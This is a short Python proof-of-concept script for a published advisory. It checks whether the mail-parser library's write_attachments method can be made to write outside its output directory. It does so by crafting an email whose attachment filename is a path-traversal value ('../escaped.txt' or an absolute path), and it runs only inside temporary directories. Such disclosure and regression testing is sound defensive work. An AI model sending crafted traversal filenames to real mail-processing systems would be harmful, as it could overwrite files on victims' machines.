"""Reference proof of concept for GHSA-fr3h-cpq2-9496.

Exits 0 if an email can make write_attachments write outside the directory it
was given. Run from the root of a mail-parser checkout.
"""
import os
import sys
import tempfile

sys.path.insert(0, os.path.join(os.getcwd(), "src"))
import mailparser  # noqa: E402

EMAIL = (
    "From: a@example.com\r\nTo: b@example.com\r\nSubject: s\r\nMIME-Version: 1.0\r\n"
    "Content-Type: multipart/mixed; boundary=B\r\n\r\n"
    "--B\r\nContent-Type: text/plain\r\n\r\nhi\r\n"
    "--B\r\nContent-Type: application/octet-stream\r\nContent-Transfer-Encoding: base64\r\n"
    'Content-Disposition: attachment; filename="{}"\r\n\r\nUFdORUQ=\r\n--B--\r\n'
)

demonstrated = False
for kind in ("relative", "absolute"):
    top = tempfile.mkdtemp()
    out = os.path.join(top, "out")
    os.mkdir(out)
    target = os.path.join(top, "escaped.txt")
    mail = mailparser.parse_from_string(EMAIL.format("../escaped.txt" if kind == "relative" else target))
    try:
        mail.write_attachments(out)
    except Exception as e:  # a fix may refuse the name instead of cleaning it
        print(f"{kind}: refused, {e!r}")
    escaped = os.path.exists(target)
    demonstrated |= escaped
    print(f"{kind}: escaped={escaped} written inside={os.listdir(out)}")
sys.exit(0 if demonstrated else 1)
